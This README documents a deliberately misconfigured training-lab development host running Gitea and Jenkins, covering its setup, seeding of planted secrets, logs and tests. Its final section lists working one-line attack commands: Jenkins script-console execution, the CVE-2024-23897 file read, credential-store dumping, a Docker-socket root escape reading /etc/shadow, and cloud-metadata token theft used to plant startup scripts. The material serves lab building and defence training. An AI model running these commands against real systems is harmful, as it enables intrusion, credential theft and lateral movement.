# dev01: source control and CI

`dev01` (10.10.20.30, server subnet) is the IT team's development host: a self-hosted Gitea with the
company's internal repositories and a Jenkins controller that builds and deploys from them. Both run in
Docker from one compose project. The host is part of the lab: it is deliberately misconfigured, see
[VULNERABILITIES](#vulnerabilities) at the end.

This file and `tests/` are removed from the bundle on the host at the end of `install.sh`.

## What runs where

| Thing | Where | Notes |
|---|---|---|
| Gitea | container `gitea`, image `gitea/gitea:1.19.4` | SQLite, data in `/srv/gitea`, logs in `/var/log/gitea` |
| Jenkins | container `jenkins`, image `jenkins/jenkins:2.426.2-lts-jdk17` | home in `/srv/jenkins`, logs in `/var/log/jenkins` |
| Compose project | `/opt/ci` (`docker-compose.yml`, `.env`, `docker-compose.override.yml`) | project name `ci` |
| Boot | restart policy `unless-stopped` plus `ci-stack.service` (`docker compose up -d`) | survives reboots |
| Docker | `docker.io` from Ubuntu, compose plugin from `docker-compose-v2` or the pinned release binary v2.24.7 | no `apt upgrade` |

Ports on the host:

| Port | Service | Reachable from |
|---|---|---|
| 3000/tcp | Gitea HTTP | internal networks; published by the edge proxy as `https://git.$BW_DOMAIN/` (Gitea `ROOT_URL`) |
| 2222/tcp | Gitea SSH (git) | internal networks |
| 8080/tcp | Jenkins | internal networks only (`http://dev01.$BW_AD_DOMAIN:8080/`) |
| 22/tcp | host SSH | internal networks; `deploy` account (password from `base.sh`, plus the key held by Jenkins) |

### Pinned versions

| Component | Version | Why this one |
|---|---|---|
| Gitea | `gitea/gitea:1.19.4` (July 2023) | old enough to look neglected, still configurable with `GITEA__section__KEY` variables |
| Jenkins | `jenkins/jenkins:2.426.2-lts-jdk17` (December 2023) | last LTS before 2.426.3, so the CLI argument file read CVE-2024-23897 is present |
| Jenkins plugins | 24 plugins in `jenkins/plugins.txt`, each with exact version and SHA-256 | the update centre no longer serves metadata for 2.426, so nothing is resolved at install time |
| docker compose (fallback only) | v2.24.7, SHA-256 checked | used when the package index has no `docker-compose-v2` |

Both image tags were checked on Docker Hub (amd64 and arm64) and are what the tests run.
The plugin set is `credentials`, `ssh-credentials`, `plain-credentials`, `credentials-binding`, `git`,
`git-client`, `mailer`, `audit-trail` and their dependencies. No Pipeline: all jobs are freestyle.

## Files in this role

    install.sh                     role entry point (run by provision/linux/run.sh as root)
    docker-compose.yml             the stack; identical on the host and in the tests
    jenkins/plugins.txt            pinned plugins: <name>:<version> <sha256>
    jenkins/init.groovy.d/         10-security.groovy (realm, admin, anonymous read),
                                   20-bootstrap.groovy (one-time import of accounts, credentials, agent)
    jenkins/audit-trail.xml        audit-trail plugin: who called what, to /var/log/jenkins/audit.log.N
    seed/stack.sh                  bring-up functions shared by install.sh and tests/run.sh
    seed/seed_gitea.py             admin, token, users, organisation, repositories (replay + push), back-dating
    seed/seed_jenkins.py           Jenkins home: config, jobs, recorded builds, bootstrap.json
    seed/fetch-plugins.sh          download + verify the plugins
    wazuh-localfiles.xml           log files for the Wazuh agent (appended by common/telemetry.sh)
    ship.conf                      log files for the evidence shipper (appended by common/telemetry.sh)
    tests/run.sh, tests/verify.py  end-to-end test on a workstation with Docker

## How seeding works

1. **Generator** (`generator/gitgen.py`, at build time). From `company.json` it writes `content/git/`:
   `users.json` (the IT employees with their generated passwords), `repos/<owner>/<name>/` (metadata, an
   ordered commit list and content-addressed blobs), `jenkins/` (job definitions, recorded builds, the
   credential list) and `secrets.json` (the answer key: every planted secret, where it is, whether it is
   still in the tip of the branch). `content/git/README.txt` describes the format. The generator is
   deterministic for a given `meta.seed` (it uses its own `random.Random(seed + 202)`).
   `customer-portal`, `corporate-website` and `internal-api` are built from the real application sources
   under `apps/` (without `tests/`, `storage/`, `VULNERABILITIES.md` and similar), spread over a
   plausible history; the other repositories are written by the generator.
2. **Gitea** (`seed/seed_gitea.py`, at install time). Waits for Gitea, creates the site admin with the
   `gitea` CLI inside the container, creates an API token for it, one account per IT employee (password =
   their generated password), the organisation named after the company's short name with an `IT` team,
   then replays every repository commit by commit with the recorded author and
   `GIT_AUTHOR_DATE`/`GIT_COMMITTER_DATE` and pushes it. Finally account, repository and activity
   timestamps in the Gitea database are moved back to match the history. Re-running skips what is complete.
3. **Jenkins** (`seed/seed_jenkins.py` before the first start, `init.groovy.d` during it). The seeder writes
   jobs and past build records (`build.xml` + console `log`) straight into the Jenkins home and puts
   `bootstrap/bootstrap.json` there. Three placeholders are resolved at that point: the Gitea token created
   in step 2, the private half of the deploy SSH key generated by `install.sh`, and commit hashes of the
   replayed repositories (so recorded builds point at commits that exist). On start the controller creates
   the admin account, imports accounts, credentials and the agent definition from `bootstrap.json`
   (encrypted with this controller's own keys) and deletes the file.
4. **Host** (`install.sh`). Installs Docker, creates the directories, puts `deploy` in the `docker` group,
   generates the deploy key pair and authorises it for `deploy` on this host, writes `/opt/ci/.env`, starts
   and seeds both services, installs the systemd unit and the logrotate rule, checks the result and removes
   the install-time copies of the token and the key.
   If the bundle carries `content/deploy_key` (the shared deployment key that web01 and app01 use), that
   key is stored in Jenkins instead of a freshly generated one, so the `deploy-ssh` credential also opens
   the other Linux servers. The generator does not ship it to dev01 today.

All jobs are tied to the agent `dev01-host` (label `linux`), which is defined but never connected. Timer
triggered jobs therefore queue instead of running: the recorded history stays as seeded and nothing on
this host ever contacts other machines by itself. The controller's own two executors are free, so a job
created by an operator (or an intruder) runs immediately.

### Repositories

| Repository | Visibility | Content |
|---|---|---|
| `<org>/customer-portal` | public | the PHP portal from `apps/portal`; `config.php` with live settings committed early, removed later |
| `<org>/corporate-website` | public | the website from `apps/website`; `NOTES.md` with the content manager login, removed later |
| `<org>/internal-api` | public | the Flask API from `apps/internal-api`; `config.json` committed, later untracked |
| `<org>/infra-scripts` | public | backup, onboarding and `gcloud` deploy scripts, per-server startup scripts, host inventory |
| `<org>/it-docs` | public | runbooks: onboarding, service accounts, VPN certificates, patching, CI |
| `<org>/ansible-linux` | **private** | half-finished Ansible for the Linux servers, `group_vars/all.yml` with the shared passwords |
| `<sysadmin>/dotfiles` | public | personal dotfiles, `.pgpass`, an accidentally committed `.bash_history` |
| `<engineer>/scratch` | owner profile `limited` | scratch scripts with hard-coded binds; hidden from anonymous, visible to any signed-in account |

`<org>` is the company's short name in lower case (`battleworld` in the sample).
In a company whose IT department has no second engineer, `scratch` belongs to the help desk technician
and is a private repository instead (no `limited` profile in that case).
If `company.json` carries `cloud.deploy_key_json`, `infra-scripts` additionally gets `keys/deploy-sa.json`
in one commit and its removal ("moved to Jenkins credentials") in a later one, and Jenkins gets the same
file as the secret-file credential `gcp-deploy-sa`. Without it no key is invented.

### Jenkins content

| Job | What it pretends to do | Leak |
|---|---|---|
| `portal-build-deploy` | builds `customer-portal`, copies it to web01 | LDAP bind, API key and JWT secret in the job script; `bash -x` console logs |
| `nightly-db-backup` | `pg_dump` of the portal database to fs01 and the bucket | database password and `svc_backup` password on the command line and in every console log |
| `ad-user-sync` | LDAP export of staff for the portal | bind account password in script and logs |
| `infra-deploy` | `gcloud compute instances add-metadata` + `gcloud compute ssh` against a chosen server | Gitea admin token in the clone URL and logs |
| `website-publish-OLD` | disabled legacy FTP publish | website content manager login |

Credential store (global domain): `svc-backup` (user/password), `deploy-ssh` (SSH private key of `deploy`,
authorised on this host), `gitea-token` (Gitea admin token), `portal-db` (user/password),
`internal-api-key` (secret text), and `gcp-deploy-sa` when a key was supplied.

## Logs

| File | Content |
|---|---|
| `/var/log/gitea/gitea.log` | Gitea application log (logins, registrations, pushes, admin actions) |
| `/var/log/gitea/access.log`, `/var/log/gitea/router.log` | HTTP access log (visitor address taken from the edge proxy's `X-Forwarded-For`) and router log |
| `/var/log/jenkins/jenkins.log` | controller log |
| `/var/log/jenkins/access.log` | HTTP access log, combined format (shows `/cli`, `/scriptText`, `/script`) |
| `/var/log/jenkins/audit.log.0` | audit trail: user, action, target |
| `/srv/jenkins/jobs/*/builds/*/log` | console logs of builds |
| `/var/lib/docker/containers/*/*-json.log` | container stdout/stderr |

All of them are listed in `wazuh-localfiles.xml` and `ship.conf`. Gitea logs to files only (not to the
container's stdout, which would double every event) and rotates them itself, the audit-trail plugin
rotates the audit log, `/etc/logrotate.d/ci-stack` handles the two Jenkins files.

## Variables used from `config/role.env`

| Variable | Use |
|---|---|
| `BW_DOMAIN` | Gitea domain and `ROOT_URL` (`https://git.$BW_DOMAIN/`), mail addresses |
| `BW_AD_DOMAIN` | Jenkins URL (`http://dev01.$BW_AD_DOMAIN:8080/`) |
| `BW_COMPANY_NAME` | Gitea application name |
| `GITEA_ADMIN_USER`, `GITEA_ADMIN_PASSWORD` | Gitea site admin |
| `JENKINS_ADMIN_USER`, `JENKINS_ADMIN_PASSWORD` | Jenkins admin (defaults `admin` / `jenkins`) |
| `BW_DEPLOY_USER`, `BW_DEPLOY_PASS` | deployment account (default `deploy`; the account itself normally comes from `common/base.sh`) |

Everything else (users, repositories, jobs, credentials) comes from `$BW_BUNDLE/content/git/`.
Two values are read from the host itself: the address of `edge*` in `$BW_BUNDLE/config/hosts.json`
(Gitea trusts `X-Forwarded-For` from that address, so `access.log` shows the visitor and not the proxy)
and the MTU of the default route's interface (the compose network uses the same MTU).

## Tests

    provision/roles/dev01/tests/run.sh

Needs Docker, git, python3 and curl. It generates the sample content, starts the same two containers from
the same compose file with the same seeding code, and verifies the result (`tests/verify.py`), including
after a restart of both containers. It uses containers `bwtest-dev-gitea` and `bwtest-dev-jenkins`,
compose project `bwtest-dev`, ports 18087 (Gitea), 18088 (Jenkins) and 18222 (git SSH) on 127.0.0.1, and
removes containers, network and work directory when it ends. `BWTEST_KEEP=1` leaves the stack up,
`BWTEST_PLUGIN_CACHE=<dir>` reuses downloaded plugins. `install.sh` itself is not exercised by the test
(it needs a real Ubuntu host): packages, systemd unit, logrotate and the `docker` group membership are
only covered by review.

## VULNERABILITIES

Everything below is intentional. `G=https://git.$BW_DOMAIN` (or `http://10.10.20.30:3000`),
`J=http://10.10.20.30:8080`, `<org>` as above. The complete list of planted secrets for an instance is
`content/git/secrets.json` in the build output (it is not left on the host).

| # | Weakness | One-line demonstration |
|---|---|---|
| 1 | **Anonymous repository browsing, secrets in history.** `REQUIRE_SIGNIN_VIEW=false`; public repositories carry credentials that were "removed" in later commits (portal `config.php`, API `config.json`, website `NOTES.md`) or never removed (backup script, `.pgpass`, service account page). | `git clone -q $G/<org>/customer-portal.git && git -C customer-portal log -p --all -- config.php \| grep -E "DB_PASS\|LDAP\|SECRET\|API_KEY"` |
| 2 | **Open self-registration, no CAPTCHA, no mail confirmation.** Any visitor gets an account; signed-in accounts also see the `limited` profile and its `scratch` repository, can create repositories and organisations and enumerate users with mail addresses (`$G/api/v1/users/search`). | `curl -s -o /dev/null -w '%{http_code}\n' $G/user/sign_up` (200, a plain form: `user_name`, `email`, `password`, `retype`) |
| 3 | **Password reuse on Gitea.** Each IT employee's Gitea password is their directory password, with no lockout on the API. | `curl -s -u <sam>:<password> $G/api/v1/user` |
| 4 | **Jenkins: anonymous read.** Job list, build history and console output without login. | `curl -s $J/job/nightly-db-backup/lastBuild/consoleText \| grep -i -m3 -E "svc_backup\|PGPASSWORD"` |
| 5 | **Jenkins: weak admin password and script console.** `admin` / `jenkins`, any signed-in user is administrator (`FullControlOnceLoggedIn`), `/script` gives code execution as the `jenkins` user in the controller container. | `C=$(curl -s -c /tmp/jc -u admin:jenkins "$J/crumbIssuer/api/json" \| python3 -c 'import sys,json;d=json.load(sys.stdin);print(d["crumbRequestField"]+":"+d["crumb"])'); curl -s -b /tmp/jc -u admin:jenkins -H "$C" --data-urlencode 'script=println "id".execute().text' $J/scriptText` |
| 6 | **CVE-2024-23897 (Jenkins < 2.426.3): CLI `@file` argument expansion.** With anonymous read the whole file comes back, without login. | `curl -sO $J/jnlpJars/jenkins-cli.jar && java -jar jenkins-cli.jar -s $J -http connect-node @/var/jenkins_home/credentials.xml` |
| 7 | **Credentials in the Jenkins store.** Domain backup account, deploy SSH key, Gitea admin token, portal database login, API key; decryptable from the script console (or offline with `secrets/master.key` + `secrets/hudson.util.Secret` read through #6). | script console: `com.cloudbees.plugins.credentials.SystemCredentialsProvider.getInstance().getCredentials().each { println it.id + " " + (it.hasProperty("password") ? it.password.plainText : it.hasProperty("secret") ? it.secret.plainText : it.privateKeys) }` |
| 8 | **Credentials in job definitions and build logs.** Job scripts carry passwords in clear text and run with `bash -x`, so every recorded console log repeats them (see the Jenkins table above). `infra-deploy` leaks the Gitea admin token, which opens the private `ansible-linux` repository. | `curl -s $J/job/infra-deploy/lastBuild/consoleText \| grep -o -m1 'gitadmin:[0-9a-f]*@'` |
| 9 | **Docker socket in the Jenkins container, `deploy` in the `docker` group.** Code execution in Jenkins (#5) or a shell as `deploy` (shared password, or the `deploy-ssh` key from #7) is root on the host. `/opt/ci/.env` is readable by the `docker` group. | `ssh deploy@10.10.20.30 "docker run --rm -v /:/host --entrypoint cat gitea/gitea:1.19.4 /host/etc/shadow"`; from the script console: `println "curl -s --unix-socket /var/run/docker.sock http://localhost/containers/json".execute().text` |
| 10 | **Over-privileged cloud identity.** The VM's service account may rewrite the metadata (startup script, SSH keys) of every other VM in the project; `infra-scripts/deploy/deploy.sh` and the `infra-deploy` job show how. Reachable from a shell on the host and from inside both containers. | `gcloud compute instances add-metadata <instance>-web01 --zone <zone> --metadata-from-file startup-script=evil.sh` (token: `curl -s -H 'Metadata-Flavor: Google' http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token`) |
| 11 | **Unpatched, pinned software.** Gitea 1.19.4 and Jenkins 2.426.2 with plugins from late 2023, no unattended upgrades, HTTP only on the internal network, git credentials sent in clear between dev01 and its clients. | `curl -s $G/api/v1/version; curl -sI $J/login \| grep -i x-jenkins` |

Typical chain: anonymous clone (1) gives the portal database password, the LDAP bind account and the
internal API key; the Jenkins logs (4) or the CLI file read (6) give `svc_backup` (Backup Operators) and
the Gitea admin token; `admin`/`jenkins` (5) gives code execution, the credential store (7), root on
dev01 through Docker (9) and from there every other VM through instance metadata (10).
